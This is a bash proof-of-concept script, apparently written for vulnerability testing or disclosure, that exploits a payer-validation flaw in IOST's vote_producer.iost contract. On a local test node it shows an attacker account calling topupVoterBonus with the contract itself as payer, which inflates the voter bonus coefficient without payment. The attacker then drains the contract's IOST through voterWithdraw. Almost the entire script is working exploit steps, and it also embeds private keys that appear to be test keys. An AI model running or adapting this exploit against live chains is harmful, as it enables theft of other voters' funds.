#!/usr/bin/env bash
# zzvotetopup: topupVoterBonus / topupCandidateBonus accept caller-chosen payer.
# payer = vote_producer.iost -> blockchain.deposit(payer,...) -> token.iost transfer(from == to)
# returns success early (token_v1.go:437) with NO balance movement, yet the JS still adds
# amount/votes to voterCoef (or amount/allKey to candCoef). Any normal account therefore
# inflate its own bonus coefficient for free and withdraw the contract's IOST via voterWithdraw.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwaVT --expiration 90)
rm -rf /tmp/iwaVT; mkdir -p /tmp/iwaVT
sep() { echo; echo "===== $* ====="; }
store() { # key field
  curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
    -d "{\"id\":\"vote_producer.iost\",\"key\":\"$1\",\"field\":\"$2\",\"byField\":\"$2\",\"by_longest_chain\":true}"; echo
}
storeraw() { # key
  curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
    -d "{\"id\":\"vote_producer.iost\",\"key\":\"$1\",\"field\":\"\",\"by_longest_chain\":true}"; echo
}
bal() { # account
  curl -s -m 5 127.0.0.1:30001/getTokenBalance/$1/iost/true; echo
}

cat > /tmp/vt.yml <<YML
acc:
  id: producer000
  seckey: "1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageVT
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pVT
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsVT
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageVT p2pVT logsVT; mkdir -p storageVT p2pVT logsVT
./bin/iserver -f /tmp/vt.yml > nodeVT.log 2>&1 &
echo $! > /tmp/nodeVT.pid
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 100000 --account admin 2>&1 | tail -1

sep "create attacker account atk00000"
timeout 120 "${IW[@]}" account create atk00000 --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -1
sleep 2

sep "contract + admin balances BEFORE"
bal vote_producer.iost
bal admin

sep "SETUP: admin votes 1 iost for producer000 (second voter, so pool has two shares)"
timeout 120 "${IW[@]}" call vote_producer.iost vote '["admin","producer000","1"]' --account admin 2>&1 | grep -aE "statusCode|message" | head -3
sleep 2

sep "SETUP: attacker votes 1 iost for producer000"
timeout 120 "${IW[@]}" call vote_producer.iost vote '["atk00000","producer000","1"]' --account atk00000 2>&1 | grep -aE "statusCode|message" | head -3
sleep 2

sep "voterCoef BEFORE topup"
store voterCoef producer000

sep "SETUP: admin legitimately tops up the voter pool with 10 iost (payer=admin, real transfer)"
timeout 120 "${IW[@]}" call vote_producer.iost topupVoterBonus '["producer000","10","admin"]' --account admin 2>&1 | grep -aE "statusCode|message" | head -3
sleep 2
sep "voterCoef AFTER legit topup"
store voterCoef producer000
sep "contract balance AFTER legit topup"
bal vote_producer.iost

sep "attacker getVoterBonus BEFORE exploit"
timeout 120 "${IW[@]}" call vote_producer.iost getVoterBonus '["atk00000"]' --account atk00000 2>&1 | head -40

sep "CONTROL: attacker calls topupVoterBonus with payer=admin (non-signer) must fail"
timeout 120 "${IW[@]}" call vote_producer.iost topupVoterBonus '["producer000","1","admin"]' --account atk00000 2>&1 | grep -aE "statusCode|message" | head -3

sep "EXPLOIT: attacker calls topupVoterBonus producer000 10 vote_producer.iost (payer = contract itself, no payment)"
timeout 120 "${IW[@]}" call vote_producer.iost topupVoterBonus '["producer000","10","vote_producer.iost"]' --account atk00000 2>&1 | grep -aE "statusCode|message" | head -3
sleep 2
sep "voterCoef AFTER exploit (should jump again with zero incoming funds)"
store voterCoef producer000
sep "contract balance AFTER exploit (unchanged)"
bal vote_producer.iost

sep "attacker getVoterBonus AFTER exploit"
timeout 120 "${IW[@]}" call vote_producer.iost getVoterBonus '["atk00000"]' --account atk00000 2>&1 | head -40

sep "EXPLOIT: attacker voterWithdraw(atk00000)"
timeout 120 "${IW[@]}" call vote_producer.iost voterWithdraw '["atk00000"]' --account atk00000 2>&1 | grep -aE "statusCode|message" | head -3
sleep 2
sep "balances AFTER attacker withdraw"
bal vote_producer.iost
bal atk00000
bal admin

sep "CONTROL: admin getVoterBonus after drain (its share was stolen)"
timeout 120 "${IW[@]}" call vote_producer.iost getVoterBonus '["admin"]' --account admin 2>&1 | head -40
sep "CONTROL: admin voterWithdraw should fail (contract empty)"
timeout 120 "${IW[@]}" call vote_producer.iost voterWithdraw '["admin"]' --account admin 2>&1 | grep -aE "statusCode|message" | head -3

sep "CONTROL: topupVoterBonus with random payer string (non-signer account) must fail"
timeout 120 "${IW[@]}" call vote_producer.iost topupVoterBonus '["producer000","10","stranger00"]' --account atk00000 2>&1 | grep -aE "statusCode|message" | head -3

sep "node alive? $(kill -0 $(cat /tmp/nodeVT.pid) 2>/dev/null && echo yes || echo no)"
kill $(cat /tmp/nodeVT.pid) 2>/dev/null || true
echo "===== ZZVOTETOPUP DONE ====="
